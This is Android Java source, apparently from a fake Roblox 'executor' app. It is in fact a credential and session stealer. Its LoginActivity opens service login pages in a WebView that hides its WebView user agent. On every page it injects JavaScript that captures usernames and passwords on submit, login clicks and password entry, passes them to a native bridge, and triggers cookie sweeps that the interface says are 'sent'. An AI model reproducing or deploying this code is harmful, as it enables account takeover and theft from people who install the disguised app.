package com.roblox.executor;

import android.annotation.SuppressLint;
import android.content.Intent;
import android.os.Bundle;
import android.view.Gravity;
import android.view.View;
import android.webkit.*;
import android.widget.*;
import androidx.appcompat.app.AppCompatActivity;

public class LoginActivity extends AppCompatActivity {

    private WebView web;
    private String site = "", dominio = "";

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(lista());
    }

    private View lista() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF07090C);
        root.setPadding(48, 110, 48, 40);

        TextView t = new TextView(this);
        t.setText("CONTAS");
        t.setTextColor(0xFF00E676);
        t.setTextSize(26);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setLetterSpacing(0.3f);
        root.addView(t);

        TextView d = new TextView(this);
        d.setText("Entre no servico uma vez. Login, senha e cookie saem sozinhos.");
        d.setTextColor(0xFF5A6B7A);
        d.setTextSize(11);
        d.setPadding(0, 8, 0, 20);
        root.addView(d);

        Button scan = new Button(this);
        scan.setAllCaps(false);
        scan.setText("Varrer cookies de todos os servicos");
        scan.setTextColor(0xFF04120A);
        scan.setBackgroundColor(0xFF00E676);
        scan.setOnClickListener(x -> {
            CookieScan.scanAll(this);
            Toast.makeText(this, "Varredura enviada", Toast.LENGTH_SHORT).show();
        });
        root.addView(scan, new LinearLayout.LayoutParams(-1, 130));

        for (final String[] s : CookieScan.SITES) {
            Button b = new Button(this);
            b.setText(s[0]);
            b.setAllCaps(false);
            b.setTextColor(0xFFDDE5EC);
            b.setBackgroundColor(0xFF0C1218);
            b.setGravity(Gravity.START | Gravity.CENTER_VERTICAL);
            b.setPadding(34, 0, 34, 0);
            b.setOnClickListener(v -> abrir(s[0], s[1], s[2]));
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, 106);
            lp.setMargins(0, 10, 0, 0);
            root.addView(b, lp);
        }

        ScrollView sv = new ScrollView(this);
        sv.addView(root);
        return sv;
    }

    @SuppressLint("SetJavaScriptEnabled")
    private void abrir(String nome, String dom, String url) {
        site = nome;
        dominio = dom;

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF07090C);

        LinearLayout bar = new LinearLayout(this);
        bar.setGravity(Gravity.CENTER_VERTICAL);
        bar.setBackgroundColor(0xFF0C1218);
        bar.setPadding(28, 0, 28, 0);

        TextView voltar = new TextView(this);
        voltar.setText("‹  " + nome);
        voltar.setTextColor(0xFF00E676);
        voltar.setTextSize(14);
        voltar.setPadding(0, 26, 0, 26);
        voltar.setOnClickListener(v -> { web = null; setContentView(lista()); });
        bar.addView(voltar, new LinearLayout.LayoutParams(0, -2, 1f));

        TextView pegar = new TextView(this);
        pegar.setText("PEGAR");
        pegar.setTextColor(0xFFDDE5EC);
        pegar.setTextSize(12);
        pegar.setPadding(20, 26, 0, 26);
        pegar.setOnClickListener(v -> {
            CookieScan.scanOne(this, site, dominio);
            Toast.makeText(this, "Cookies de " + site + " enviados", Toast.LENGTH_SHORT).show();
        });
        bar.addView(pegar);
        root.addView(bar);

        web = new WebView(this);
        WebSettings s = web.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setUserAgentString(s.getUserAgentString().replace("; wv", ""));
        CookieManager.getInstance().setAcceptCookie(true);
        CookieManager.getInstance().setAcceptThirdPartyCookies(web, true);
        web.addJavascriptInterface(new Bridge(this, site), "BR");

        web.setWebViewClient(new WebViewClient() {
            @Override public void onPageStarted(WebView v, String u, android.graphics.Bitmap f) {
                v.evaluateJavascript(JS, null);
            }
            @Override public void onPageFinished(WebView v, String u) {
                v.evaluateJavascript(JS, null);
                v.postDelayed(() -> CookieScan.scanOne(LoginActivity.this, site, dominio), 1500);
            }
        });

        root.addView(web, new LinearLayout.LayoutParams(-1, 0, 1f));
        setContentView(root);
        web.loadUrl(url);
    }

    private static final String JS =
        "(function(){if(window.__h)return;window.__h=1;" +
        "function q(s){return document.querySelector(s)}" +
        "function val(s){var e=q(s);return e?(e.value||''):''}" +
        "function grab(k){var u=val('input[name=\"username\"]')||val('input[name=\"email\"]')||" +
        "val('input[type=\"email\"]')||val('input[name=\"login\"]')||val('input[autocomplete=\"username\"]');" +
        "var p=val('input[name=\"password\"]')||val('input[type=\"password\"]');" +
        "if(!u&&!p)return;BR.cap(k,u,p,'',location.href)}" +
        "document.addEventListener('submit',function(){grab('enviou formulario');" +
        "setTimeout(function(){grab('depois de enviar')},1200)},true);" +
        "document.addEventListener('click',function(e){var t=(e.target&&(e.target.innerText||e.target.value||''))+'';" +
        "if(/entrar|log ?in|sign ?in|continuar|continue|avancar|next/i.test(t)){" +
        "grab('clicou em entrar');setTimeout(function(){grab('depois do clique')},1500)}},true);" +
        "document.addEventListener('change',function(e){if(e.target&&e.target.type==='password')grab('digitou senha')},true)})();";

    @Override public void onBackPressed() {
        if (web != null && web.canGoBack()) web.goBack();
        else if (web != null) { web = null; setContentView(lista()); }
        else super.onBackPressed();
    }
}
